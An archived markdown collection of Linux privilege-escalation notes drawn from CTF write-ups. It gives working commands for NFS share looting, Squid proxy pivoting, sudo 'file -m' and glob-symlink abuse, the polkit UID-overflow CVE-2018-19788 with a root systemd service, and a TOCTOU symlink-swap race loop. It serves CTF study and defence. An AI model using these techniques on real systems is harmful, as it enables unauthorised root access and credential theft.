# Linux Privilege Escalation and Service Exploitation (archived sections)

<!-- Moved out of ctf-misc/linux-privesc.md by the diet (step 5). Each block below is the pre-diet text of
     one section or line range; reduced sections are archived whole, including the
     lines that stayed in the live file. See DIET_REPORT.md. -->

<!-- diet: archive | concept | pre-diet lines 177-192 | showmount -e / mount -t nfs is basic enumeration. -->
## NFS Share Exploitation for Sensitive Data (Slonik HTB)

Enumerate and mount NFS (Network File System) shares to find database backups, SSH keys, and config files with credentials:
```bash
showmount -e TARGET
# /var/backups (everyone)
# /home        (everyone)
mount -t nfs TARGET:/var/backups /mnt/backups
mount -t nfs TARGET:/home /mnt/home
# Check for: database backups, SSH keys, config files with credentials
```

**Key insight:** NFS shares exported with `(everyone)` access require no authentication. Always check `showmount -e` early in enumeration -- exposed `/home` directories often contain SSH keys, and `/var/backups` frequently holds database dumps with credentials.

---

<!-- diet: archive | concept | pre-diet lines 213-227 | curl -x through Squid on 3128 to reach 127.0.0.1 services is basic proxy pivoting. -->
## Squid Proxy Pivoting to Internal Services (Bamboo HTB)

Route traffic through a Squid proxy to reach internal services not directly accessible:
```bash
# Enumerate internal services through Squid proxy
curl -x http://TARGET:3128 http://127.0.0.1:9191/app
curl -x http://TARGET:3128 http://127.0.0.1:8080/
# Set proxy for all tools:
export http_proxy=http://TARGET:3128
```

**Key insight:** Squid proxies on port 3128 are a pivot point to internal services bound to 127.0.0.1. Set `http_proxy` globally and access internal admin panels, databases, and APIs that are invisible from external scans.

---

<!-- diet: reduce | writeup | pre-diet lines 255-271 | Kept the file -m pattern, exact invocation and the -i -r chain; the GTFOBins-style insight and References go. -->
## sudo file -m Magic File Directory Traversal (OTW Advent 2018)

**Pattern:** Sudoers rule permits `file` with no argument restrictions. `file -m <path>` tells it to read "magic" definitions from a user-specified directory, and it emits filenames from that directory in error messages even when the target is otherwise unreadable.

```bash
sudo -u santa file -m /root/ .
# Error output lists every filename under /root/
```

Chain with `file -m /path/to/file -i -r .` to read file contents into the error channel when the file command tries to compile entries as magic.

**Key insight:** Sudoers audits usually focus on the main binary, not its secondary flags. `file -m`, `tar --to-command`, `find -exec`, and `awk -f` all turn an innocuous sudo rule into directory listing or command execution. Enumerate sudo rules with `sudo -l` and then look up GTFOBins for each entry.

**References:** OverTheWire Advent 2018 — Lostpresent, writeup 12785

---

<!-- diet: reduce | writeup | pre-diet lines 272-291 | Well-known CVE; Pattern line keeps the UID > INT_MAX condition, the constant and the systemctl step. -->
## CVE-2018-19788 — polkit UID Integer Overflow → Systemd RCE (OTW Advent 2018)

**Pattern:** polkit treated UIDs greater than `INT_MAX` (`2147483647`) as "unknown user" and *skipped* authentication. Create a user with `UID = 4020181224`, then run `systemctl enable --now /path/to/pwn.service` — polkit lets the call through without prompting, and systemd runs the service as root.

```bash
useradd -u 4020181224 -m loluser
su loluser
# ~/pwn.service:
# [Service]
# ExecStart=/bin/bash -c 'cat /root/flag > /tmp/out'
systemctl enable --now /home/loluser/pwn.service
cat /tmp/out
```

**Key insight:** Any integer-based permission check that compares with signed integers breaks for UID > INT_MAX. The patched version of polkit treats invalid UIDs as `root`'s opposite — *always deny*. Remembering the numeric constant 4020181224 lets you spot vulnerable boxes immediately.

**References:** OverTheWire Advent Bonanza 2018 — writeup 12764

---

<!-- diet: reduce | writeup | pre-diet lines 292-311 | Pattern line states the sudoers glob rule and the symlink trick; the rest is walkthrough and defence notes. -->
## Sudo Glob Path + Symlink Confused Deputy via vim (STEM CTF 2019)

**Pattern:** `/etc/sudoers` grants vim on a glob path — `ctf ALL=(root) NOPASSWD: /usr/bin/vim /home/ctf/*/*/HackMe2.txt`. The glob constrains the *pathname*, not the *file it refers to*. Create any matching path as a symlink to `/root/flag.txt` and vim will happily dereference it and open the real target with root privileges.

```bash
# Set up directory tree that matches /home/ctf/*/*/HackMe2.txt
mkdir -p ~/a/b
ln -s /root/flag.txt ~/a/b/HackMe2.txt

# sudo resolves the pathname string, but open() follows the symlink
sudo /usr/bin/vim /home/ctf/a/b/HackMe2.txt
# :!cat % inside vim prints /root/flag.txt contents
```

**Key insight:** Sudoers path matching happens on the literal argv string, but the binary itself dereferences symlinks. Any "edit only this file" sudo rule that uses a wildcard is exploitable this way — not just vim (also `less`, `cat`, `head`, `tail`, `cp`, `chmod`, `truncate`, any tool that open()s the path). Defense requires `secure_path`, absolute paths without globs, and ideally a file-reading helper that calls `realpath()` and checks against an allow-list.

**References:** STEM CTF: Cyber Challenge 2019 — January 8 2014, writeup 13301

---

<!-- diet: archive | concept | pre-diet lines 312-333 | stat()/open() TOCTOU symlink-swap race with two bash loops is textbook. -->
## TOCTOU Symlink Swap Race on FileChecker (STEM CTF 2019)

**Pattern:** A setuid binary checks a path's ownership/permissions with `stat()` and only then `open()`s it (or vice versa) — the classic Time-Of-Check / Time-Of-Use window. Run two tight loops in parallel: one rapidly alternates a symlink between a dummy file (that passes the check) and `/root/flag.txt` (that the attacker cannot read), the other invokes the checker and greps for the flag marker. Eventually the two line up and the checker reads the flag while it passed validation on the dummy.

```bash
# redirect.sh — swap the symlink forever
while true; do
    ln -sf dummy.txt link
    ln -sf /root/flag.txt link
done &

# runfile.sh — hammer the vulnerable binary; print when it leaks MCA{
while true; do
    ./FileChecker link 2>/dev/null | grep -m1 'MCA{' && break
done
```

Run them concurrently in the same shell (`./redirect.sh &` then `./runfile.sh`) and wait — usually a few seconds to a minute. Tighten the race with `renameat2(RENAME_EXCHANGE)` or a userfaultfd/inotify-synced swap if the loop is too slow.

**Key insight:** Any two-syscall access pattern on a path (e.g. `stat()` then `open()`, `access()` then `fopen()`) is racey. `access(2)` in particular is explicitly documented as unsafe for security decisions. Defense uses `openat()` + `fstat()` on the returned fd, or `O_NOFOLLOW` to reject symlinks entirely. As an attacker, flip the symlink at ~1M ops/sec with a bash loop or a C program using `renameat2`.

**References:** STEM CTF: Cyber Challenge 2019 — Race You, writeup 13376
